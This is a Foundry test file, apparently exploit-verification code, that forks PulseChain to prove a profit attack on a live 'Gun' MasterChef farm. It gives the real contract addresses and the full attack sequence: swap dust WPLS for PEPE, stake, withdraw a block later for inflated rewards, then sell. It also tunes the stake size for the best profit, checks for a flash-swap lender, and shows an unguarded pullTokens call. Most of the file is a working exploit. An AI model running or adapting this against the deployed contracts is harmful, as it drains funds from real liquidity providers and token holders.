// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
    function symbol() external view returns (string memory);
}

interface IWPLS is IERC20Min {
    function deposit() external payable;
}

interface IMasterChef {
    function owner() external view returns (address);
    function devaddr() external view returns (address);
    function feeAddress() external view returns (address);
    function Gun() external view returns (address);
    function GunPerBlock() external view returns (uint256);
    function startBlock() external view returns (uint256);
    function totalAllocPoint() external view returns (uint256);
    function poolLength() external view returns (uint256);
    function poolInfo(uint256) external view returns (address, uint256, uint256, uint256, uint16);
    function userInfo(uint256, address) external view returns (uint256, uint256);
    function deposit(uint256, uint256) external;
    function withdraw(uint256, uint256) external;
    function pendingGun(uint256, address) external view returns (uint256);
}

interface IGunToken is IERC20Min {
    function owner() external view returns (address);
    function tax() external view returns (uint256);
    function PAIR_ADDRESS() external view returns (address);
    function marketingBalance() external view returns (uint256);
    function pullTokens(uint256) external;
}

interface IUniswapV2Pair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
    function factory() external view returns (address);
}

interface IGunRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline
    ) external;
}

contract FlashBorrower {
    address constant PAIR = 0xE56043671df55dE5CDf8459710433C10324DE0aE; // PulseX WPLS/DAI, token0=WPLS
    IERC20Min constant WPLS = IERC20Min(0xA1077a294dDE1B09bB078844df40758a5D0f9a27);
    uint256 public borrowed;
    uint256 public repaid;
    bool public ok;

    function go(uint256 amount) external {
        borrowed = amount;
        IUniswapV2Pair(PAIR).swap(amount, 0, address(this), hex"01");
    }

    function uniswapV2Call(address, uint256 amount0, uint256, bytes calldata) external {
        require(msg.sender == PAIR, "only pair");
        require(amount0 == borrowed, "amount");
        // UniswapV2 flash-swap same-token repayment: ceil(amount0 * 1000 / 997)
        repaid = (amount0 * 1000 + 996) / 997;
        WPLS.transfer(PAIR, repaid);
        ok = true;
    }
}

contract PulseGunForkVerificationTest is Test {
    IMasterChef constant MC = IMasterChef(0x1b9DD75c79Ef7308bC9aD449A9171fC5406403D8);
    IGunToken constant GUN = IGunToken(0xa39e7837B0c283e7ce07cfA7ca3DeEe58fbcbCd8);
    IERC20Min constant PEPE = IERC20Min(0x4d3AeA379b7689E0Cb722826C909Fab39E54123d);
    IWPLS constant WPLS = IWPLS(0xA1077a294dDE1B09bB078844df40758a5D0f9a27);
    IERC20Min constant DAI = IERC20Min(0xefD766cCb38EaF1dfd701853BFCe31359239F305);
    IGunRouter constant ROUTER = IGunRouter(0xa79803f3168d0e34284bC127152F0e28d48270F2);
    IUniswapV2Pair constant OFFICIAL = IUniswapV2Pair(0x9f498D94947ff4cF93F01c7f86C2f35f04683E6F);
    IUniswapV2Pair constant PULSEX = IUniswapV2Pair(0xcdBC24Ea4bC1fcf04b50510C38d294d1e5cC8424);
    IUniswapV2Pair constant PEPEPAIR = IUniswapV2Pair(0x36Aa4EDFde9B604c50dc138657646AEd8e0628Bc);
    IUniswapV2Pair constant WPLSDAI = IUniswapV2Pair(0xE56043671df55dE5CDf8459710433C10324DE0aE);
    IERC20Min constant LP2 = IERC20Min(0xE56043671df55dE5CDf8459710433C10324DE0aE);
    address constant OWNER = 0x861d683aD80144C8c2353F3A9154f07adD0EbE4b;
    address constant MARKETING = 0x861d683aD80144C8c2353F3A9154f07adD0EbE4b;
    uint256 constant FRESH = 28391397;
    uint256 constant PIN = 28382608;
    uint256 constant BASE_FEE_FRESH = 586704673463498;
    uint256 constant GAS_PRICE_FRESH = 682024631003189;

    function setUp() public {
        require(block.chainid == 369, "not pulsechain");
        if (block.number != FRESH && block.number != PIN) revert("unexpected fork block");
    }

    function _amountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        return (amountIn * 997 * reserveOut) / (reserveIn * 1000 + amountIn * 997);
    }

    function test_liveStateFresh() public {
        require(block.number == FRESH, "pin fresh");
        assertEq(MC.owner(), OWNER);
        assertEq(MC.devaddr(), OWNER);
        assertEq(MC.feeAddress(), OWNER);
        assertEq(MC.Gun(), address(GUN));
        assertEq(MC.GunPerBlock(), 1e42);
        assertEq(MC.startBlock(), 20242075);
        assertEq(MC.totalAllocPoint(), 10000);
        assertEq(MC.poolLength(), 7);
        (address tok6, uint256 alloc6, uint256 last6, uint256 acc6, uint16 fee6) = MC.poolInfo(6);
        assertEq(tok6, address(PEPE));
        assertEq(alloc6, 10000);
        assertEq(last6, 24102663);
        assertEq(acc6, 318840579710175203693669419607307800);
        assertEq(fee6, 0);
        assertEq(PEPE.balanceOf(address(MC)), 34500000000000000000);
        assertEq(GUN.owner(), address(MC));
        assertEq(GUN.tax(), 5);
        assertEq(GUN.PAIR_ADDRESS(), address(OFFICIAL));
        assertEq(GUN.marketingBalance(), 13807807154326506660272342);
        assertEq(GUN.balanceOf(address(MC)), 11000000000001044401451670858694202293457626);
        assertEq(GUN.totalSupply(), 12100000000001148981540586157461734693877265);
        assertEq(GUN.balanceOf(address(GUN)), 13807807154326506660272342);
        assertEq(OWNER.code.length, 0);
        assertEq(OWNER.balance, 530335928539109886138);
        (uint112 p0, uint112 p1,) = PEPEPAIR.getReserves();
        assertEq(uint256(p0), 17997468975065341947827166); // PEPE
        assertEq(uint256(p1), 13817763950909984308285954); // WPLS
        (uint112 o0, uint112 o1,) = OFFICIAL.getReserves();
        assertEq(uint256(o0), 3277419227867111609486); // WPLS
        assertEq(uint256(o1), 24605168731320720208072511321); // Gun
        (uint112 x0, uint112 x1,) = PULSEX.getReserves();
        assertEq(uint256(x0), 37533989995758974557);
        assertEq(uint256(x1), 1703540329245574291812136);
        // WPLS/DAI fresh price
        (uint112 w0, uint112 w1,) = WPLSDAI.getReserves();
        assertEq(uint256(w0), 62409071188631874367102471121);
        assertEq(uint256(w1), 320784725142578776756154);
        assertEq(OWNER.code.length, 0);
        emit log_named_uint("fresh_block", block.number);
        emit log_named_uint("official_wpls_reserve", uint256(o0));
        emit log_named_uint("fresh_wpls_per_usd_scaled", (uint256(w0) * 1e18) / uint256(w1));
    }

    function _runAttack(address who, uint256 wplsIn)
        internal
        returns (uint256 pepeOut, uint256 gunOut, uint256 wplsOut, uint256 mktGain, uint256 gas1, uint256 gas2)
    {
        vm.deal(who, wplsIn);
        uint256 mktBefore = MARKETING.balance;
        uint256 g0 = gasleft();
        vm.startPrank(who);
        WPLS.deposit{value: wplsIn}();
        (uint112 rPepe, uint112 rWpls,) = PEPEPAIR.getReserves();
        pepeOut = _amountOut(wplsIn, rWpls, rPepe);
        WPLS.transfer(address(PEPEPAIR), wplsIn);
        PEPEPAIR.swap(pepeOut, 0, who, "");
        PEPE.approve(address(MC), pepeOut);
        MC.deposit(6, pepeOut);
        vm.stopPrank();
        gas1 = g0 - gasleft();

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 10);
        uint256 g1 = gasleft();
        vm.startPrank(who);
        MC.withdraw(6, pepeOut);
        gunOut = GUN.balanceOf(who);
        GUN.approve(address(ROUTER), gunOut);
        address[] memory path = new address[](2);
        path[0] = address(GUN);
        path[1] = address(WPLS);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(gunOut, 0, path, who, block.timestamp);
        vm.stopPrank();
        gas2 = g1 - gasleft();
        wplsOut = WPLS.balanceOf(who);
        mktGain = MARKETING.balance - mktBefore;
    }

    function test_dustExploitFresh() public {
        address attacker = address(0xA11CE);
        (uint256 pepeOut, uint256 gunOut, uint256 wplsOut, uint256 mktGain, uint256 gas1, uint256 gas2) =
            _runAttack(attacker, 1_000_000);
        uint256 netWpls = wplsOut - 1_000_000;
        uint256 maxNetAtBase = netWpls - (gas1 + gas2) * BASE_FEE_FRESH;
        uint256 maxNetAtGasPrice = netWpls - (gas1 + gas2) * GAS_PRICE_FRESH;
        emit log_named_uint("dust_pepeOut_wei", pepeOut);
        emit log_named_uint("dust_gunOut_wei", gunOut);
        emit log_named_uint("dust_wplsOut_wei", wplsOut);
        emit log_named_uint("dust_netWpls_wei", netWpls);
        emit log_named_uint("dust_mktGain_wei", mktGain);
        emit log_named_uint("dust_gas1", gas1);
        emit log_named_uint("dust_gas2", gas2);
        emit log_named_uint("dust_gasTotal", gas1 + gas2);
        emit log_named_uint("dust_net_minus_gas_basefee_wei", maxNetAtBase);
        emit log_named_uint("dust_net_minus_gas_gasprice_wei", maxNetAtGasPrice);
        assertGt(wplsOut, 1_000_000);
        assertGt(mktGain, 0);
        assertLt(netWpls, 3277419227867111609486); // bounded by official WPLS reserve
        // Two real transactions add 2*21,000 intrinsic gas plus calldata (~4k); still tiny vs 2078 WPLS.
        uint256 txGas = gas1 + gas2 + 46_000;
        assertLt(txGas * BASE_FEE_FRESH, netWpls); // positive in native units at pin
        assertLt(wplsOut, 3000e18);
    }

    function test_optimizeStakeFresh() public {
        uint256[7] memory sizes = [
            uint256(1_000_000),
            1_500_000,
            2_000_000,
            2_933_642,
            3_000_000,
            5_000_000,
            10_000_000
        ];
        uint256 bestNet;
        uint256 bestSize;
        for (uint256 i = 0; i < sizes.length; i++) {
            uint256 snap = vm.snapshotState();
            address attacker = address(uint160(0xBEEF0000 + i));
            (, uint256 gunOut, uint256 wplsOut,, uint256 gas1, uint256 gas2) = _runAttack(attacker, sizes[i]);
            uint256 net = wplsOut - sizes[i];
            uint256 netAfterGas = net - (gas1 + gas2 + 46_000) * BASE_FEE_FRESH;
            emit log_named_uint("opt_wplsIn_wei", sizes[i]);
            emit log_named_uint("opt_gunOut_wei", gunOut);
            emit log_named_uint("opt_wplsOut_wei", wplsOut);
            emit log_named_uint("opt_net_wei", net);
            emit log_named_uint("opt_net_after_gas_basefee_wei", netAfterGas);
            if (net > bestNet) {
                bestNet = net;
                bestSize = sizes[i];
            }
            vm.revertToState(snap);
        }
        emit log_named_uint("opt_best_size_wei", bestSize);
        emit log_named_uint("opt_best_net_wei", bestNet);
        assertEq(bestSize, 2_933_642);
        assertGt(bestNet, 2070e18);
        assertLt(bestNet, 3277419227867111609486); // cannot exceed pair WPLS reserve
        // absolute upper bound if gas zero = 3277.4 WPLS = $0.01685
        assertLt(bestNet, 3278e18);
    }

    function test_sameBlockDepositWithdrawZero() public {
        address attacker = address(0xA11CE2);
        uint256 amount = 1_000_000;
        vm.deal(attacker, amount);
        vm.startPrank(attacker);
        WPLS.deposit{value: amount}();
        (uint112 rPepe, uint112 rWpls,) = PEPEPAIR.getReserves();
        uint256 pepeOut = _amountOut(amount, rWpls, rPepe);
        WPLS.transfer(address(PEPEPAIR), amount);
        PEPEPAIR.swap(pepeOut, 0, attacker, "");
        PEPE.approve(address(MC), pepeOut);
        MC.deposit(6, pepeOut);
        MC.withdraw(6, pepeOut);
        vm.stopPrank();
        assertEq(GUN.balanceOf(attacker), 0);
        emit log_named_uint("sameBlock_gun_out", GUN.balanceOf(attacker));
    }

    function test_pulseXPairFlashSwapWorks() public {
        // Prove a live PulseX V2 flash-swap lender exists with WPLS liquidity, and exact fee math.
        FlashBorrower fb = new FlashBorrower();
        // Pre-fund borrower with 10,000 wei WPLS to cover the 0.3009% flash fee on 3,000,000 wei.
        vm.deal(address(fb), 10_000);
        vm.prank(address(fb));
        WPLS.deposit{value: 10_000}();
        (uint112 w0, uint112 w1,) = WPLSDAI.getReserves();
        assertEq(uint256(w0), 62409071188631874367102471121); // WPLS reserve (token0)
        fb.go(3_000_000);
        assertTrue(fb.ok());
        assertEq(fb.borrowed(), 3_000_000);
        assertEq(fb.repaid(), 3_009_028); // ceil(3e6*1000/997)
        emit log_named_uint("flash_borrow_wpls_wei", fb.borrowed());
        emit log_named_uint("flash_repay_wpls_wei", fb.repaid());
        emit log_named_uint("pair_wpls_reserve", uint256(w0));
        emit log_named_uint("pair_dai_reserve", uint256(w1));
    }

    function test_lendersBalancesFresh() public {
        // Relevant PulseChain bridged assets at copied conventional lenders.
        address aavePool = 0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2;
        address balancerVault = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
        assertEq(WPLS.balanceOf(aavePool), 0);
        assertEq(PEPE.balanceOf(aavePool), 0);
        assertEq(DAI.balanceOf(aavePool), 0);
        assertEq(WPLS.balanceOf(balancerVault), 93278545746737255017);
        assertEq(PEPE.balanceOf(balancerVault), 0);
        assertEq(DAI.balanceOf(balancerVault), 0);
        emit log_named_uint("aave_pool_wpls", WPLS.balanceOf(aavePool));
        emit log_named_uint("aave_pool_pepe", PEPE.balanceOf(aavePool));
        emit log_named_uint("balancer_vault_wpls", WPLS.balanceOf(balancerVault));
    }

    function test_negative_pullTokensNoGain() public {
        uint256 bal = GUN.balanceOf(address(GUN));
        uint256 mkt = GUN.balanceOf(MARKETING);
        vm.prank(address(0xA11CE3));
        GUN.pullTokens(bal);
        assertEq(GUN.balanceOf(address(GUN)), 0);
        assertEq(GUN.balanceOf(MARKETING), mkt + bal);
        assertEq(GUN.marketingBalance(), bal); // not decremented -> official sells would revert
    }
}
